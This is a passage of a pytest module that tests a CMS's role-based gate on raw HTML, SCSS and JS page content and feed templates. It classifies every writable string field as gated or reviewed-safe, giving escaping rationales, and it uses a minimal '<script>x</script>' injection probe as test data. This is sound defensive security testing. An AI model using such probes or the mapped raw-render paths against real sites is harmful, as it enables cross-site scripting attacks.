"""SEC-01 — the raw-code role gate on /api/pages* (role × content_mode × buffer).

Pays the security sign-off ADR-0005 deferred and never took: the page's
`html`/`js`/`scss` buffers were gated on an "admin is trusted — one operator"
premise that ADR-0026 (multi-user) and ADR-0027 (four tiers) deleted, leaving
`require_user` — ANY authenticated role, `author` included — as the only gate on
content the renderer hands our own CSP nonce (page-view.tsx:134).

The contract under test (see core/content_privilege.py for the escalation chain):

  | Surface                     | Required tier |
  |-----------------------------|---------------|
  | content_mode == 'code'      | editor        |
  | html / scss buffers         | editor        |
  | js buffer                   | AGENCY        |
  | CodeBlock (presence)        | editor        |
  | CodeBlock.html / .scss      | editor        |
  | CodeBlock.js                | AGENCY        |
  | feeds[].item_html           | editor        |  ← SEC-01a
  | feeds[].item_css            | editor        |  ← SEC-01a
  | hero_text.code (presence)   | editor        |  ← HERO-02
  | hero_text.code.html / .scss | editor        |  ← HERO-02
  | hero_text.code.js           | AGENCY        |  ← HERO-02

Orly's rule, generalized after SEC-01a: **privilege attaches to the content
presented, not to the container it arrives in.** The same markup is the same
privilege as `html`, as `blocks[].html`, or as `feeds[].item_html`.

AC map (Angela's SEC-01 / DOD-7) — each AC names the test that proves it:

  AC-01.01  test_ac_01_01_author_cannot_create_code_mode_page
  AC-01.02  test_ac_01_02_author_cannot_set_html_or_scss[...]  (POST + PUT × html/scss)
  AC-01.03  test_ac_01_03_editor_and_admin_cannot_set_js[...]
  AC-01.04  test_ac_01_04_agency_may_set_js
            test_ac_01_04_editor_tier_may_set_html_and_scss[...]
  AC-01.05  test_ac_01_05_author_cannot_place_a_code_block
  AC-01.06  test_ac_01_06_author_may_use_blocks_mode_without_a_code_block
  AC-01.07  test_ac_01_07_truth_table_role_x_content_mode_x_buffer
  AC-01.08  test_ac_01_08_reads_unaffected_code_page_still_renders_for_anonymous

SEC-01a (the feeds[] bypass Orly found, proven end-to-end as a real `author`):

  AC-01a.01 test_ac_01a_01_author_cannot_set_feed_item_template_on_create/_on_update
  AC-01a.02 test_ac_01a_02_every_binding_kind_is_gated[rss|static|module]
  AC-01a.03 test_ac_01a_03_orlys_full_chain_is_broken_at_step_one
  AC-01a.04 test_ac_01a_04_author_may_still_place_a_feed_without_a_template
  AC-01a.05 test_ac_01a_05_editor_tier_may_set_feed_templates[editor|admin|agency]
  AC-01a.06 test_ac_01a_06_every_string_field_in_the_write_tree_is_classified
            test_the_enumeration_test_would_have_caught_the_sec_01a_bypass
"""

from __future__ import annotations

import re
import types
import uuid
from collections.abc import Iterator
from typing import Annotated, Any, Literal, Union, get_args, get_origin

import pytest
from pydantic import BaseModel
from sqlalchemy.ext.asyncio import AsyncSession

from core.auth import ROLES_AGENCY_TIER, ROLES_EDITOR_TIER
from core.content_privilege import (
    _FEED_FIELD_TIERS,
    _FIELD_TIERS,
    CODE_BLOCK_TYPE,
    CODE_CONTENT_MODE,
    content_demands,
    unmet_demand,
)
from models import Page
from schemas.blocks import CodeBlock, ContentMode
from schemas.feeds import (
    ModuleFeedBinding,
    RssFeedBinding,
    StaticFeedBinding,
    _FeedBindingBase,
)
from schemas.pages import PageCreate, PageUpdate
from tests.conftest import make_role_client

ALL_ROLES = ("agency", "admin", "editor", "author")


def _put_body(**over: Any) -> dict[str, Any]:
    """A minimal valid PUT body. html/js/scss are REQUIRED by PageUpdate, so every
    save presents all three — which is precisely why the gate keys on whether a
    buffer is NON-EMPTY rather than merely present."""
    body: dict[str, Any] = {"title": "T", "html": "", "js": "", "scss": ""}
    body.update(over)
    return body


# ---- Guard tests: the gate cannot be silently unhooked from the schema -----
#
# Orly's standing rule — "if the contract can be satisfied incorrectly and
# silently, the contract is wrong; fix the type, not the docstring." These assert
# that the privilege table still names REAL fields. Rename `js` to `script` in the
# schema and the gate would quietly match nothing and let every payload through;
# these tests fail loudly instead.


def test_privilege_table_names_real_page_schema_fields() -> None:
    for field in _FIELD_TIERS:
        assert field in PageCreate.model_fields, f"PageCreate lost the {field!r} buffer"
        assert field in PageUpdate.model_fields, f"PageUpdate lost the {field!r} buffer"


def test_privilege_table_names_real_code_block_fields() -> None:
    for field in _FIELD_TIERS:
        assert field in CodeBlock.model_fields, f"CodeBlock lost the {field!r} buffer"


def test_feed_privilege_table_names_real_binding_fields() -> None:
    """SEC-01a — same rename guard for the feed template fields. They are declared on
    `_FeedBindingBase`, so EVERY concrete kind must carry them; if a kind ever stops
    inheriting them the gate's walk over that kind silently guards nothing."""
    for field in _FEED_FIELD_TIERS:
        assert field in _FeedBindingBase.model_fields, f"_FeedBindingBase lost {field!r}"
        for kind in (RssFeedBinding, StaticFeedBinding, ModuleFeedBinding):
            assert field in kind.model_fields, f"{kind.__name__} no longer carries {field!r}"


def test_privileged_fields_have_no_pydantic_alias() -> None:
    """Cesar, SEC-01 review: `_FIELD_TIERS`/`_FEED_FIELD_TIERS` are keyed on model
    field NAMES, but the gate reads the RAW request body. Those coincide only
    because no buffer declares `Field(alias=...)` — and until now nothing pinned
    that. A future alias would silently unhook the gate (Pydantic would happily
    populate `html` from an aliased wire key the gate never inspects) while every
    other test still passed. This is the pin.
    """
    checks: list[tuple[type[BaseModel], dict[str, Any]]] = [
        (PageCreate, _FIELD_TIERS),
        (PageUpdate, _FIELD_TIERS),
        (CodeBlock, _FIELD_TIERS),
        (RssFeedBinding, _FEED_FIELD_TIERS),
        (StaticFeedBinding, _FEED_FIELD_TIERS),
        (ModuleFeedBinding, _FEED_FIELD_TIERS),
    ]
    for model, table in checks:
        for field in table:
            info = model.model_fields[field]
            assert info.alias is None, (
                f"{model.__name__}.{field} declares alias={info.alias!r} — the gate reads "
                f"the raw body by field NAME and would no longer see it"
            )
            assert info.validation_alias is None, (
                f"{model.__name__}.{field} declares validation_alias — same problem"
            )


def test_code_block_has_no_ungated_raw_code_field() -> None:
    """Pin CodeBlock's shape. Every field on it except the discriminator is raw code,
    so ADDING one is adding an ungated raw-code surface. This test fails on that
    change, forcing whoever adds it to give it a tier in `_FIELD_TIERS`. The gate
    cannot infer "is this field raw code?" on its own — so we make forgetting loud.
    """
    assert set(CodeBlock.model_fields) == {"type", *_FIELD_TIERS}


def test_code_constants_track_the_schema() -> None:
    """The gate's magic strings must be the schema's actual values, or it guards
    nothing. CODE_BLOCK_TYPE is derived from the model; CODE_CONTENT_MODE is
    asserted against the ContentMode literal here."""
    assert CODE_BLOCK_TYPE == get_args(CodeBlock.model_fields["type"].annotation)[0]
    assert CODE_CONTENT_MODE in get_args(ContentMode)
    assert "content_mode" in PageUpdate.model_fields


def test_js_is_agency_only_and_html_scss_are_editor_tier() -> None:
    """The tier split itself, asserted rather than assumed. `js` is narrower than
    html/scss because it is the buffer we hand the CSP nonce — if someone widens it
    to editor-tier, that is a security decision that must break a test first."""
    assert _FIELD_TIERS["js"] == ROLES_AGENCY_TIER
    assert _FIELD_TIERS["html"] == ROLES_EDITOR_TIER
    assert _FIELD_TIERS["scss"] == ROLES_EDITOR_TIER
    assert "editor" not in ROLES_AGENCY_TIER
    assert "admin" not in ROLES_AGENCY_TIER
    assert "author" not in ROLES_EDITOR_TIER


def test_the_module_docstring_table_says_what_the_code_does_for_a_code_sample() -> None:
    """BACKLOG-0497 item 6. The module's table is the rule a reviewer reads first, and after
    v1.1.1 its code-sample row still said editor while the walk skips the block (John,
    2026-10-17: "open code sample to authors"). A reviewer trusting the row would think authors
    are refused one. The row and the code are held together here."""
    import core.content_privilege as cp

    rows = {
        m.group(1).strip(): m.group(2).strip()
        for m in re.finditer(r"^\s*\|\s*([^|]+?)\s*\|\s*([^|]+?)\s*\|\s*$", cp.__doc__ or "", re.M)
    }
    sample_row = next((tier for surface, tier in rows.items() if "code SAMPLE" in surface), None)
    assert sample_row is not None, "the docstring table lost its code-sample row"
    sample = {"type": cp.CODE_SAMPLE_BLOCK_TYPE, "code": "<script>x</script>"}
    assert content_demands({"blocks": [sample]}) == []
    assert "editor" not in sample_row and "AGENCY" not in sample_row, (
        f"the docstring says a code sample needs {sample_row!r}; the code demands no tier"
    )


# ---- AC-01a.06 — fail-closed on the ENUMERATION ---------------------------
#
# WHAT THIS TEST DOES AND DOES NOT PROVE — read before trusting it.
#
# The weak part of this gate was never the named fields; it was the ENUMERATION.
# `_FIELD_TIERS`/`_FEED_FIELD_TIERS` are allowlists applied at specific payload
# locations, so any NEW jsonb field carrying author markup is ungated by default and
# silently — fail-open. `feeds[].item_html` is the proof: FEEDS-02 added it, nobody
# classified it, and it sat author-writable and raw-rendered until Orly found it.
# The rename guards above would never have caught that; they only prove the fields
# we already named still exist.
#
# What this test CANNOT do, stated plainly so nobody mistakes it for more: it cannot
# identify "this field reaches a raw render." `blocks[].alt` and `blocks[].html` are
# both `str | None`; nothing in the Python type distinguishes them. Knowing that one
# is `dangerouslySetInnerHTML`'d and the other is escaped DOM text requires taint
# analysis across Python → JSON → TypeScript → React. That is not mechanically
# available here, and a test that CLAIMED to do it would be theater.
#
# So it is inverted into something that IS mechanically decidable and honestly
# fail-closed: **every string field in the page-write tree must be CLASSIFIED.**
# Either it is gated (in one of the tables, at a location the gate walks) or it is
# explicitly reviewed-as-unprivileged with a written reason. A new field is in
# neither set → this test fails → a human must make the call.
#
# Keyed on PATH, not field name, and that is load-bearing: it is what encodes Orly's
# rule that privilege attaches to the content, not the container. A name-keyed test
# would see a future `galleries[].html` as "html — already registered" and pass,
# while the gate (which does not walk galleries[]) never inspected it. Path-keyed,
# `galleries[].html` is a new path → unclassified → fails.
#
# The residual limit, named: this catches FORGETTING, not being WRONG. Classify a
# genuinely dangerous field as unprivileged and the test goes green. Forgetting is
# what actually happened here — twice — so it is the failure mode worth mechanizing.

# Every string path the gate inspects, DERIVED from the gate's own tables so the two
# can never disagree: add a field to a table and the expected set grows with it.
_GATED_PATHS: frozenset[str] = frozenset(
    {*_FIELD_TIERS}
    | {f"blocks[].{f}" for f in _FIELD_TIERS}
    | {f"feeds[].{f}" for f in _FEED_FIELD_TIERS}
    # HERO-02 — the Hero Text composition's optional CodeBlock, the fourth container.
    # Derived from _FIELD_TIERS like blocks[] above, so the per-field split (js AGENCY,
    # html/scss editor) can never drift between the two locations.
    | {f"hero_text.code.{f}" for f in _FIELD_TIERS}
)

# Reviewed and judged NOT to be raw-render content. Each entry is a decision with a
# reason, not a rubber stamp. ADR-0023 §7 is the load-bearing invariant for the block
# model: there is NO HTML in the author model — every field below renders as escaped
# DOM text, and every public href goes through the one edge allow-list (core.href).
# BACKLOG-0427 — every inline prose run's href (a TextRun: paragraph, list item, small print,
# table cell, FAQ answer) goes through core.href.safe_inline_href: safe_href's allow-list plus ONE
# plain mailto: address (no ?headers, no second recipient, no %-escapes). Rendered by renderInline
# through the client mirror and esc(); a mailto: link gets no target/rel. Destinations (CTA,
# redirect, source, gallery, credit) stay on safe_href.
_INLINE_HREF = "safe_inline_href: the safe_href allow-list + one plain mailto: (BACKLOG-0427)"

_REVIEWED_UNPRIVILEGED: dict[str, str] = {
    # -- Page metadata: escaped DOM text or constrained identifiers ------------
    "title": "escaped DOM text (the <title> + heading); never raw-rendered",
    "slug": "SLUG_REGEX-constrained; routing identifier, not content",
    "parent_slug": "slug-shaped; resolved to a row id, never rendered",
    "search_phrase": "escaped; AEO phrase stored verbatim, rendered as text",
    "meta_description": "escaped into <meta content>; bounded 320",
    "og_title": "escaped into <meta property=\"og:title\" content>; bounded 70",
    "subtitle": (
        "escaped DOM text — rendered as {subtitle} inside an <h2> by page-view.tsx, so "
        "React escapes it. It never enters the html buffer, a module body, an inline "
        "<style> or a dangerouslySetInnerHTML; bounded 400"
    ),
    "module_key": "constrained + must name an INSTALLED module (422 otherwise)",
    "feeds[].scope": (
        "MODULE_FEED_SCOPE_REGEX-constrained to `facet:value` over [A-Za-z0-9_-] — no "
        "whitespace, no path, no wildcard, no markup character can survive the write edge. "
        "It is never RENDERED at all: it is split by the owning module and both halves are "
        "used as BOUND PARAMETERS in a SQLAlchemy filter (region code / service slug), so it "
        "reaches neither HTML nor SQL text. An unknown facet degrades to the unscoped feed "
        "rather than raising, so a stale value cannot become an injection surface either."
    ),
    "hero_media_id": (
        "UUID-shape-constrained at the write edge (MEDIA_ID_REGEX) — cannot carry a "
        "url()/src break-out, safe by construction; resolved to a /api/media URL"
    ),
    "thumbnail_media_id": (
        "UUID-shape-constrained at the write edge (MEDIA_ID_REGEX, ALBUM-01) — cannot "
        "carry a url()/src break-out, safe by construction; resolved to a /api/media URL"
    ),
    "tag_slugs[]": "each must name an existing tag (422 otherwise)",
    "byline": (
        "escaped DOM text (BACKLOG-0209) — it reaches a reader only as `author_display_name` "
        "parts, which the blog renders through the escaping `html` tagged template "
        "(blog-post-body.ts renderPostMeta) and into `BlogPosting.author` through "
        "serializeJsonLd's `<` escape; never the html buffer, an inline <style> or a "
        "dangerouslySetInnerHTML; bounded 120. Changing it is editor-tier "
        "(_require_editor_for_byline) — an attribution gate, not a markup gate"
    ),
    # -- Page-level structured data (BACKLOG-0149). None of these reaches a raw render:
    # every one is emitted ONLY as a JSON value through `serializeJsonLd` (the `<`-escaping
    # serializer, ADR-0041) into a <script type="application/ld+json"> — never DOM, never
    # an inline <style>, never a template. Orly's read is the allow-list itself
    # (schemas/structured_data.py): closed `type`, capped strings, https-only sameAs.
    "structured_data.name": "JSON value via serializeJsonLd only; bounded 200",
    "structured_data.job_title": "JSON value via serializeJsonLd only; bounded 200",
    "structured_data.same_as[]": (
        "https://-only, ≤500 chars, ≤10 entries at the write edge; emitted as JSON `sameAs` "
        "strings — never an href, never followed server-side"
    ),
    "structured_data.image_media_id": (
        "UUID-shape-constrained at the write edge; resolved to a /api/media URL inside the "
        "JSON `image` value, same posture as hero_media_id"
    ),
    # BACKLOG-0500 — the Service's two strings, the same posture as name/job_title: emitted
    # only as JSON values through serializeJsonLd, and in the Workbench as React-escaped
    # field values. `type` and `provider` are closed Literals, not free strings.
    "structured_data.description": "JSON value via serializeJsonLd only; bounded 1000",
    "structured_data.area_served": "JSON value via serializeJsonLd only; bounded 200",
    # -- Blocks: ADR-0023 §7 — no HTML in the author model --------------------
    "blocks[].alt": "escaped DOM text (img alt)",
    "blocks[].caption": "escaped DOM text",
    "blocks[].title": "escaped DOM text",
    "blocks[].label": "escaped DOM text (tags/CTA lead-in)",
    "blocks[].media_id": "media-library UUID",
    "blocks[].gallery_name": "references a galleries[] binding by name",
    "blocks[].feed_name": "references a feeds[] binding by name",
    # NB: blocks[].embed_url was retired on develop (ADR-0035 — the raw-iframe MediaBlock
    # embed superseded by the VideoBlock youtube facade); removed here when the stale
    # check flagged it on the SEC-01 rebase (2026-07-16).
    # -- The panel placement (FEEDS-04). These three deserve more than one line each,
    #    because a feed rendered in a panel is the FIRST block output that lands inside a
    #    `data-tlr-primitive` mount — and a mount's children ARE re-inserted through
    #    dangerouslySetInnerHTML by PrimitiveLayer.tsx. That is a raw path, so the gate is
    #    right to stop here, and "it's a block, blocks are safe" is not the answer.
    #
    #    The answer is that the raw path re-inserts ALREADY-ESCAPED markup, and escaping
    #    survives the round trip. The renderer esc()'s each value into system-generated
    #    markup server-side; the enhancer then reads `el.innerHTML`, which SERIALIZES the
    #    parsed DOM — and serialization re-escapes text nodes. A `<script>` an author typed
    #    is a text node reading `&lt;script&gt;` in the source, still a text node reading
    #    `&lt;script&gt;` after the round trip, and a text node in the panel. It is never
    #    parsed as markup at any hop. What would break this is a renderer emitting one of
    #    these values RAW into the mount; that is the re-review trigger, not the copy.
    "blocks[].panel.title": (
        "escaped twice and rendered as text: emitted attribute-escaped into "
        "data-tlr-props JSON, then parsed by parseMount and passed as the side-panel "
        "primitive's `title` prop, which React renders as a text node. It reaches the "
        "raw innerHTML copy only as an ATTRIBUTE value, never as panel content; bounded 120"
    ),
    "blocks[].panel.trigger_label": (
        "escaped DOM text on a system-generated <button> that sits OUTSIDE the mount "
        "element entirely, so it is not part of the innerHTML copy at all; bounded 80"
    ),
    "blocks[].panel.intro": (
        "escaped DOM text in a system-generated <p> INSIDE the mount — the one field here "
        "that transits the dangerouslySetInnerHTML copy. Safe because it transits it "
        "already escaped and innerHTML serialization re-escapes text nodes, so it is a "
        "text node before, during and after; the author cannot express markup (ADR-0023 "
        "§7 — no HTML in the author model) and no raw emitter touches it; bounded 280"
    ),
    "blocks[].image.alt": "escaped DOM text",
    "blocks[].image.caption": "escaped DOM text — esc() in <figcaption> (section-render.ts, 0372)",
    "blocks[].image.media_id": "media-library UUID",
    "blocks[].anchor": (
        "BACKLOG-0416 — pattern ^[a-z][a-z0-9-]{0,59}$ (no quote, angle bracket or space can "
        "pass), tlr- reserved; emitted only as an id/href fragment through esc() "
        "(section-render.ts, toc-render.ts)"
    ),
    "blocks[].eyebrow": (
        "BACKLOG-0421 — escaped DOM text: esc() into a fixed <div class=\"tlr-section-eyebrow\"> "
        "before the h2 (section-render.ts); plain text, no marks or href; bounded 80"
    ),
    "blocks[].headline.inlines[].text": "escaped DOM text (h2 runs)",
    "blocks[].content[].inlines[].text": "escaped DOM text (p/h3 runs)",
    "blocks[].content[].inlines[].href": _INLINE_HREF,
    "blocks[].content[].inlines[].cite_id": "internal anchor id, matched to a citation",
    "blocks[].content[].href": "safe_href allow-list (CTA)",
    "blocks[].content[].label": "escaped DOM text (CTA label)",
    # -- The Section list (John, 2026-08-01). Classified after reading renderList in
    #    section-render.ts: a bullet's runs go through renderInlines — the SAME escaped
    #    emitter a paragraph's runs use, not a second copy of it — so `text` is esc()'d DOM
    #    text, `href` goes through the one safeHref allow-list, and `cite_id` resolves to an
    #    internal anchor. No dangerouslySetInnerHTML anywhere on the path; the <ul>/<li>
    #    tags are fixed literals the author cannot select. Reusing the paragraph's emitter is
    #    what makes these three fields inherit the paragraph's review rather than needing a
    #    new one — but the PATHS are new, so the gate correctly demanded this entry.
    "blocks[].content[].items[].inlines[].text": "escaped DOM text (li runs, renderInlines)",
    "blocks[].content[].items[].inlines[].href": _INLINE_HREF,
    "blocks[].content[].items[].inlines[].cite_id": "internal anchor id, matched to a citation",
    # -- The content table (BACKLOG-0340): author-tier, no raw path. Headers are esc()'d into
    #    <th> AND into the data-label attribute; cells go through renderInlines like a paragraph.
    "blocks[].columns[]": "escaped DOM text (th) and escaped attribute value (data-label)",
    "blocks[].rows[].cells[].inlines[].text": "escaped DOM text (table cell runs, renderInlines)",
    "blocks[].rows[].cells[].inlines[].href": _INLINE_HREF,
    "blocks[].rows[].cells[].inlines[].cite_id": "internal anchor id, matched to a citation",
    # -- A cell's note (BACKLOG-0374): author-tier, no raw path, no author markup. The label is
    #    esc()'d into the <button>, the JS-off <a> and their aria-label; the title is esc()'d
    #    into the visible note title AND, as JSON.stringify → esc(), into the side-panel mount's
    #    single-quoted data-tlr-props (the feed panel's proven pairing), where the enhancer reads
    #    it as `h2.textContent`, never as HTML. The body's runs go through renderSectionContent →
    #    renderInlines, the paragraph's escaped emitter. The enhancer's `innerHTML` copy of the
    #    mount re-parses that SSR markup, so escaped text stays text; ids and the trigger's
    #    data-tlr-opens are renderer-built (tlr-note-{t}-{r}-{c}), never author data.
    "blocks[].rows[].cells[].note.label": "escaped DOM text and escaped attribute (aria-label)",
    "blocks[].rows[].cells[].note.title": (
        "escaped DOM text; escaped JSON in data-tlr-props, read by the enhancer as textContent"
    ),
    "blocks[].rows[].cells[].note.content[].inlines[].text": "escaped DOM text (renderInlines)",
    "blocks[].rows[].cells[].note.content[].inlines[].href": _INLINE_HREF,
    "blocks[].rows[].cells[].note.content[].inlines[].cite_id": "internal anchor id, no id stamped",
    "blocks[].rows[].cells[].note.content[].items[].inlines[].text": "escaped DOM text (li runs)",
    "blocks[].rows[].cells[].note.content[].items[].inlines[].href": _INLINE_HREF,
    "blocks[].rows[].cells[].note.content[].items[].inlines[].cite_id": (
        "internal anchor id, no id stamped"
    ),
    # BACKLOG-0506 — the facts block (schemas/facts_block.py, lib/facts-render.ts).
    "blocks[].rows[].label": "escaped DOM text (the <dt>, facts-render esc())",
    "blocks[].rows[].values[].text": "escaped DOM text (the <dd>, facts-render esc())",
    "blocks[].rows[].values[].href": "safe_href allow-list — FactValue validator + render safeHref",
    "blocks[].citations[].cid": "internal anchor id",
    "blocks[].citations[].title": "escaped DOM text",
    "blocks[].citations[].note": "escaped DOM text",
    "blocks[].citations[].url": "safe_href allow-list",
    "blocks[].questions[].prompt[].text": "escaped DOM text (FAQ question)",
    "blocks[].questions[].answer[].inlines[].text": "escaped DOM text (FAQ answer)",
    "blocks[].questions[].answer[].inlines[].href": _INLINE_HREF,
    "blocks[].questions[].answer[].inlines[].cite_id": "internal anchor id",
    # -- BlockquoteBlock (BLOCKS-11) + VideoBlock (BLOCKS-12) — landed on develop
    #    under this gate; surfaced by THIS test on the SEC-01 rebase (2026-07-16) and
    #    classified after reading both render paths (blockquote-render.ts,
    #    video-render.ts — every field esc()'d, no dangerouslySetInnerHTML/{@html};
    #    Svelte doesn't render these blocks). This is the fail-closed guard doing its
    #    job: a new field is unclassified until a human checks its render path.
    "blocks[].quote": "escaped DOM text — esc(quote) in <blockquote> (blockquote-render.ts)",
    "blocks[].attribution": "escaped DOM text — esc() in <figcaption>",
    "blocks[].source": "escaped DOM text — esc() inside <cite>",
    "blocks[].source_url": "safe_href allow-list — backend _source_url validator + render safeHref",
    "blocks[].background_media_id": "media-library UUID — encodeURIComponent+esc in src attr",
    "blocks[].youtube_id": "shape-bounded ^[A-Za-z0-9_-]{11}$ at the edge; esc() on emit",
    # BACKLOG-0367: read in video-render.ts — responsiveSrc → mediaSrc (encodeURIComponent), then
    # esc() into src and srcset; never a CSS url(), never raw HTML. Same as background_media_id.
    "blocks[].cover_media_id": "media-library UUID — encodeURIComponent+esc in src/srcset attrs",
    # -- The VIDEO GALLERY (BACKLOG-0393). Classified after reading video-gallery-render.ts and
    #    video-lightbox.ts: every film field is esc()'d on emit (text into a <span>, the id and the
    #    title into button data- attributes and the aria-label), the lightbox reads them back with
    #    `textContent`/`dataset`, never innerHTML, and the id is re-checked against the 11-char
    #    shape before any iframe src is built. The gallery's own `title`/`cover_media_id` share
    #    the names classified above. `aspect` is a Literal, so the walk skips it.
    "blocks[].items[].youtube_id": (
        "shape-bounded ^[A-Za-z0-9_-]{11}$ at the edge, re-checked before an iframe, esc()"
    ),
    "blocks[].items[].title": "escaped DOM text and escaped attributes (aria-label, data-)",
    "blocks[].items[].caption": "escaped DOM text; the lightbox sets it as textContent",
    # BACKLOG-0396: a film's description reaches only its VideoObject, through serializeJsonLd.
    "blocks[].items[].description": "JSON-LD only (video-jsonld.ts); serializeJsonLd escapes <",
    "blocks[].items[].cover_media_id": "media-library UUID — encodeURIComponent+esc in src/srcset",
    # BACKLOG-0447 AC-5: a film's Featured in, read in featured-page.ts. Shape-bounded at the edge
    # to a same-site page address (two slugs and a `/`, no scheme, host or leading `/`); at render
    # it is only a lookup KEY among the published pages. The href is built from the matched page
    # row (`/` + its own slugs), never from the stored string, and esc()'d into the <a>; no match,
    # no link. `show_title` is a StrictBool, so the walk skips it.
    "blocks[].featured_in": "page-address key, shape-bounded; href from the page row, esc()",
    "blocks[].items[].featured_in": "page-address key, bounded; href from the page row, esc()",
    # BACKLOG-0498: a single video's key moments and its transcript Section. A moment's label is
    # esc()'d DOM text in its link (video-render.ts) and a plain JSON-LD string (serializeJsonLd
    # escapes <). The anchor is SectionAnchor-shaped and only ever COMPARED with the page's own
    # Section anchors; it is never emitted. Its seconds are StrictInts, so the walk skips them.
    "blocks[].moments[].label": "escaped DOM text in its link; JSON-LD via serializeJsonLd",
    "blocks[].transcript_anchor": "SectionAnchor-shaped lookup key; compared, never rendered",
    # -- The CTA CONTEXT FRAME (ADR-0085), shared by SignupBlock and PanelBlock.
    #    `title` / `description` were the signup's `heading` / `body` until 0.9.18; the rename
    #    is why this entry moved rather than a new field appearing. Both are esc()'d DOM text in
    #    `cta-frame.ts` (no dangerouslySetInnerHTML on either path).
    #
    #    The frame's IMAGE is the part worth reading twice. `media_id` is interpolated into a
    #    URL that reaches the page, and an unvalidated media id is a known sink in this tree —
    #    so it is emitted only through `mediaSrc` (encodeURIComponent) and then escaped on emit,
    #    the two-guard pattern media-url.ts's own header sets out. `alt` is required by the
    #    schema and escaped like any other DOM text.
    #    `title` is NOT re-listed here: this map is keyed by field NAME across every block type,
    #    and `blocks[].title` is already classified above. That is the map working as designed —
    #    one name, one classification, whichever block carries it.
    "blocks[].description": "escaped DOM text — esc() in the frame's <p> (cta-frame.ts)",
    "blocks[].submit_label": "escaped DOM text — esc() as the button label",
    "blocks[].redirect_url": "safe_href allow-list — backend _safe_redirect + render safeHref",
    # -- The CODE SAMPLE (BACKLOG-0417). Classified after reading code-sample-render.ts: `code` is
    #    esc()'d whole into <pre><code> (text that LOOKS like markup is the point, and it stays a
    #    text node), `language` is esc()'d into a <span> and the pre's aria-label, and `caption`
    #    shares the name classified above (esc() in <figcaption>, and in the aria-label). No
    #    dangerouslySetInnerHTML, no highlighting JS. Placing one demands no tier since v1.1.1
    #    (CODE_SAMPLE_BLOCK_TYPE is skipped by the walk), so these fields are not in _FIELD_TIERS.
    "blocks[].code": "escaped DOM text — esc() whole inside <pre><code>; never run (0417)",
    "blocks[].language": "escaped DOM text and escaped attribute (aria-label); a label only",
    # -- The SMALL PRINT (BACKLOG-0414). Its runs are a paragraph's RichInline, rendered by
    #    smallprint-render.ts through renderInlines — the paragraph's own escaped emitter — so
    #    the three run paths inherit the paragraph's review; the paths are new, hence the entries.
    #    `marker` is never rendered (a tool's handle in the stored JSON).
    "blocks[].inlines[].text": "escaped DOM text (renderInlines, the paragraph's emitter)",
    "blocks[].inlines[].href": _INLINE_HREF,
    "blocks[].inlines[].cite_id": "internal anchor id, matched to a citation",
    "blocks[].marker": "slug-pattern ^[a-z0-9][a-z0-9-]{0,59}$; stored only, never rendered",
    # BACKLOG-0429 — a Signup block's own destination list. NEVER RENDERED: signup-render.ts
    # emits only the page id and the block index (its own test asserts the id is absent from the
    # markup); the email module reads this off the stored block server-side. Shape-bounded at the
    # edge to ^[A-Za-z0-9_-]{1,64}$. Which TIER may set a destination is a routing question, not
    # a raw-render one: BACKLOG-0441 gates it on change, against the stored page, in
    # routers/_pages/update.py (`_require_editor_for_new_signup_list`).
    "blocks[].list_ref": "never rendered — a provider list id read server-side; shape-bounded",
    # -- Feed bindings: config + VALUES, not templates -------------------------
    "feeds[].name": "SLUG_REGEX-constrained binding identifier",
    "feeds[].title": "escaped DOM text (display heading)",
    "feeds[].url": "https-only at the edge; resolve-time SSRF guard at fetch",
    "feeds[].module_key": "constrained; must name an installed module's declared feed",
    "feeds[].feed_ref": "constrained; must be a ref that module declares",
    "feeds[].meta.source": "escaped DOM text (provenance label)",
    "feeds[].meta.business_name": "escaped DOM text",
    "feeds[].meta.profile_url": "safe_href allow-list at render (03c)",
    # NOTE (flagged to Orly, SEC-01a): an OPEN author-supplied field map. These are
    # feed VALUES, not a template — escaped at render per FeedField.kind (§6), and the
    # single `html`-kind path (description_html) is bleach-sanitized server-side. It is
    # classified unprivileged on that basis, but it is the one entry here I am least
    # certain of: the kind assignment for a `static` feed's discovered fields is not
    # obviously author-proof, and this walker cannot enumerate an open map's keys.
    # Wants a second pair of eyes rather than my say-so.
    "feeds[].records[]{}": "feed VALUES, escaped by FeedField.kind at render (§6)",
    # -- Hero Text (HERO-02): author TEXT, one gated code slot -----------------
    #    Classified after reading the render path (TextHero.tsx): eyebrow/headline/body
    #    are React text children — escaped by React itself, no dangerouslySetInnerHTML —
    #    and `body` is split on blank lines by the RENDERER, so the paragraph structure
    #    is never author markup. The CTA reuses the Section CallToAction whole, so its
    #    two fields are the same decision already made at blocks[].content[]. The code
    #    slot is NOT here: it is gated above, in _GATED_PATHS.
    "hero_text.eyebrow": "escaped DOM text (React child) — kicker above the h1",
    "hero_text.headline": "escaped DOM text (React child) — the page h1",
    "hero_text.body": "escaped DOM text — renderer splits blank lines into <p>, not the author",
    "hero_text.cta.label": "escaped DOM text (CTA label) — same CallToAction as blocks[]",
    "hero_text.cta.href": "safe_href allow-list — same CallToAction validator as blocks[]",
    # -- Galleries: ADR-0021 — escaped text + media ids ------------------------
    "galleries[].name": "binding identifier referenced from the page",
    "galleries[].title": "escaped DOM text",
    "galleries[].items[].alt": "escaped DOM text",
    "galleries[].items[].caption": "escaped DOM text",
    "galleries[].items[].credit": "escaped DOM text",
    "galleries[].items[].keywords[]": "escaped DOM text (AEO keywords)",
    "galleries[].items[].href": "safe_href allow-list",
    "galleries[].items[].media_id": "media-library UUID",
}


def _terminal_types(ann: Any, in_list: bool = False) -> Iterator[tuple[Any, bool]]:
    """Flatten Annotated / Optional / Union / list[...] down to terminal annotations,
    carrying whether the terminal was reached through a list (so the path can say
    `blocks[]` rather than `blocks`)."""
    origin = get_origin(ann)
    if origin is Annotated:
        yield from _terminal_types(get_args(ann)[0], in_list)
        return
    if origin in (Union, types.UnionType):
        for arg in get_args(ann):
            if arg is not type(None):
                yield from _terminal_types(arg, in_list)
        return
    if origin in (list, set, tuple, frozenset):
        for arg in get_args(ann):
            if arg is not Ellipsis:
                yield from _terminal_types(arg, True)
        return
    yield ann, in_list


def _walk_str_paths(
    model: type[BaseModel], prefix: str = "", seen: frozenset[Any] = frozenset()
) -> Iterator[str]:
    """Every string-ish leaf path reachable from `model`, plus open dict maps.

    `Literal`-typed fields are skipped: a closed vocabulary cannot carry markup, and
    including them would bury the real fields in noise (`kind`, `type`, `status`).
    `seen` guards the recursive block model against cycles.
    """
    if model in seen:
        return
    seen = seen | {model}
    for name, field in model.model_fields.items():
        for terminal, in_list in _terminal_types(field.annotation):
            origin = get_origin(terminal)
            if origin is Literal:
                continue
            suffix = "[]" if in_list else ""
            if origin is dict:
                yield f"{prefix}{name}{suffix}{{}}"
